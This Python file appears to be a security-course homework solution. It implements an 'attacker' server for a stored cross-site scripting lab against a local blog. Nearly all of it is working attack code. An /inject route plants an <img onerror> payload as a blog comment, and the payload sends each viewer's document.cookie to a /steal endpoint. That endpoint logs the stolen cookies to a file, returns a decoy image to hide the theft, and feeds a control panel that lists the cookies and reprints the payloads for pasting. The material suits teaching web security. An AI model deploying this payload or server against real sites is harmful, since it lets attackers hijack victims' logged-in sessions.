#!/usr/bin/env python3
"""
Attacker / "eval" server - Security Homework 8, Assignment 1 (XSS).
Lecture deck sec_N4, slide 89.

This is "the second server" from the assignment. It does three things:

  1. /inject  - posts a malicious COMMENT to the vulnerable blog
                (blog_server.py). The comment is an <img> that, when the blog
                renders it unescaped, runs JavaScript in the victim's browser:
                it reads document.cookie (the victim's session cookie) and
                sends it here to /steal.

  2. /steal   - receives a stolen cookie, stores it, and returns the
                "cookie monster" image - so the injected <img> loads cleanly
                and the victim sees nothing suspicious (slide 89).

  3. /         - the attacker's control panel: lists every session cookie
                stolen "from all sites", plus the cookie monster photo.

Stolen cookies are kept in a JSON file (no database, slide 94).

Run:   python3 eval_server.py        # http://localhost:8081
Target blog (default):  http://localhost:8080
"""

import json
import os
import threading
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs, urlencode

HOST = "localhost"
PORT = int(os.environ.get("PORT", "8081"))
BLOG = os.environ.get("BLOG", "http://localhost:8080")

HERE = os.path.dirname(os.path.abspath(__file__))
STOLEN_FILE = os.path.join(HERE, "stolen.json")
LOCK = threading.Lock()

SELF = "http://%s:%d" % (HOST, PORT)

# The payload planted as a blog comment. The blog renders it unescaped, the
# <img> fails its first load (src=x), onerror fires and re-points the image at
# our /steal endpoint with the victim's cookie appended. /steal answers with
# the cookie monster, so the <img> then shows the cookie monster photo.
PAYLOAD = (
    '<img src=x '
    'onerror="this.onerror=null;'
    "this.src='" + SELF + "/steal?c='+encodeURIComponent(document.cookie)\">"
)

# A simpler proof-of-execution payload (slide 88) - offered on the home page.
PAYLOAD_ALERT = "<img src=x onerror=\"alert('XSS on the blog')\">"

# --- cookie monster (inline SVG) ---------------------------------------------
COOKIE_MONSTER = """<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200" viewBox="0 0 200 200">
<circle cx="100" cy="100" r="92" fill="#4aa6dd"/>
<circle cx="72" cy="74" r="26" fill="#fff"/><circle cx="128" cy="74" r="26" fill="#fff"/>
<circle cx="72" cy="78" r="11" fill="#111"/><circle cx="128" cy="78" r="11" fill="#111"/>
<path d="M48 126 q52 50 104 0 q-20 36 -52 36 q-32 0 -52 -36 Z" fill="#17202a"/>
<circle cx="150" cy="138" r="20" fill="#caa25a"/>
<circle cx="144" cy="132" r="2.6" fill="#6b4f1d"/><circle cx="157" cy="140" r="2.6" fill="#6b4f1d"/>
<circle cx="148" cy="145" r="2.6" fill="#6b4f1d"/>
<text x="100" y="192" font-family="Arial" font-size="13" fill="#fff" text-anchor="middle">COOKIE MONSTER</text>
</svg>"""


def load_stolen():
    try:
        with open(STOLEN_FILE, encoding="utf-8") as f:
            return json.load(f)
    except (FileNotFoundError, json.JSONDecodeError):
        return []


def save_stolen(items):
    with open(STOLEN_FILE, "w", encoding="utf-8") as f:
        json.dump(items, f, ensure_ascii=False, indent=2)


class Handler(BaseHTTPRequestHandler):
    server_version = "EvalCorp/1.0"

    def log_message(self, fmt, *args):
        print("[eval] " + (fmt % args))

    def _send(self, body, status=200, ctype="text/html; charset=utf-8"):
        data = body.encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        u = urlparse(self.path)
        q = parse_qs(u.query)
        if u.path == "/steal":
            cookie = q.get("c", [""])[0]
            ref = self.headers.get("Referer", "?")
            with LOCK:
                items = load_stolen()
                items.append({"cookie": cookie, "from": ref})
                save_stolen(items)
            print("[eval] STOLE cookie: %r (from %s)" % (cookie, ref))
            self._send(COOKIE_MONSTER, ctype="image/svg+xml")
        elif u.path in ("/cookie-monster", "/cookie-monster.svg"):
            self._send(COOKIE_MONSTER, ctype="image/svg+xml")
        elif u.path == "/inject":
            self._inject()
        elif u.path == "/":
            self._index()
        else:
            self._send("<h1>404</h1>", status=404)

    def _inject(self):
        """Post the malicious comment to the blog (the 'second server adds a
        comment with an image on the first server')."""
        url = BLOG + "/comment?" + urlencode({"text": PAYLOAD})
        ok, detail = False, ""
        try:
            with urllib.request.urlopen(url, timeout=5) as r:
                ok = r.status in (200, 303)
                detail = "HTTP %s" % r.status
        except Exception as e:  # noqa: BLE001 - demo tool, report any failure
            detail = repr(e)
        print("[eval] injected payload into blog: ok=%s (%s)" % (ok, detail))
        msg = ("Injected the stealing comment into the blog."
               if ok else "Injection failed: %s" % detail)
        self._send("""<!doctype html><meta charset="utf-8">
          <p>%s</p>
          <p><a href="%s" target="_blank">open the blog</a> (viewing it as a
          victim fires the payload) &middot; <a href="/">control panel</a></p>"""
                   % (msg, BLOG))

    def _index(self):
        items = load_stolen()
        rows = "\n".join(
            "<tr><td>#%d</td><td style='word-break:break-all'><code>%s</code></td>"
            "<td>%s</td></tr>" % (i + 1, s["cookie"] or "(empty)", s["from"])
            for i, s in enumerate(items)
        ) or '<tr><td colspan="3"><i>No cookies stolen yet. Inject the payload, then view the blog as a victim.</i></td></tr>'
        esc = lambda s: s.replace("<", "&lt;").replace(">", "&gt;")
        self._send("""<!doctype html><html><head><meta charset="utf-8">
<title>EvalCorp control panel</title>
<style>body{{font-family:system-ui,Arial;max-width:820px;margin:28px auto;padding:0 16px;color:#111}}
table{{border-collapse:collapse;width:100%%}}td,th{{border:1px solid #ccc;padding:6px;font-size:13px;text-align:left}}
pre{{background:#0f172a;color:#e2e8f0;padding:10px;border-radius:8px;white-space:pre-wrap;word-break:break-all}}</style>
</head><body>
<h1 style="color:#b00">EvalCorp control panel</h1>
<img src="/cookie-monster.svg" width="120">
<h2>Stolen session cookies (from all sites)</h2>
<table><tr><th>#</th><th>cookie</th><th>stolen from</th></tr>{rows}</table>

<h2>How to run the attack</h2>
<p>One click: <a href="/inject">inject the stealing comment into the blog</a>.
Then open the blog and view it as any victim - their cookie appears above.</p>

<p>Or paste a payload yourself into the blog's comment box:</p>
<h4>1. Proof it runs (slide 88)</h4>
<pre>{alert}</pre>
<h4>2. Steal the session cookie (slide 89)</h4>
<pre>{steal}</pre>
</body></html>""".format(rows=rows, alert=esc(PAYLOAD_ALERT), steal=esc(PAYLOAD)))


def main():
    srv = ThreadingHTTPServer((HOST, PORT), Handler)
    print("[*] EvalCorp attacker server on %s   (target blog: %s)" % (SELF, BLOG))
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\n[eval] bye")


if __name__ == "__main__":
    main()
